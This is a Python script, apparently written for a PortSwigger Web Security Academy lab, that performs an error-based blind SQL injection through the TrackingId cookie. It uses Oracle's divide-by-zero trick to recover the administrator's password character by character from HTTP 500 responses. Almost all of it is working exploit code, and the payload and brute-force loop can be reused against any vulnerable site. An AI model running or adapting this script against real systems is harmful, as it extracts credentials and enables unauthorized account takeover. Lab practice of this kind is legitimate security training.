


#!/usr/bin/env python3
from pwn import *
import requests
import signal
import sys
import string
import time
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

signal.signal(signal.SIGINT, def_handler)

# Variables globales
url = 'https://0af8009c037231b3817b6b5e008a007b.web-security-academy.net/'
tracking_id = 'r8CCBpxXJBtRguQe'
characters = string.ascii_lowercase + string.digits

def makeSQLi():
    password = 'g8'
    p1 = log.progress("Fuerza bruta SQLi")
    p1.status("Reanudando ataque Blind SQLi...")

    p2 = log.progress("Password")
    p2.status(password)

    session = requests.Session()
    session.verify = False

    for position in range(3, 21):
        found_char = False
        for char in characters:
            payload = f"'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator' AND SUBSTR(password,{position},1)='{char}')||'"
            cookies = {
                'TrackingId': tracking_id + payload
            }

            p1.status(f"Probando posición {position}: {char}")

            for intento in range(5):
                try:
                    r = session.get(url, cookies=cookies, timeout=30)
                    break
                except requests.RequestException:
                    p1.status(f"Retraso en pos {position} ({char}), reintento {intento + 1}/5...")
                    time.sleep(2)
            else:
                log.failure("El servidor dejó de responder (verifica si la sesión sigue activa).")
                sys.exit(1)

            if r.status_code == 500:
                password += char
                p2.status(password)
                found_char = True
                break

        if not found_char:
            break

    p1.success("Proceso finalizado")
    p2.success(password)

if __name__ == '__main__':
    makeSQLi()
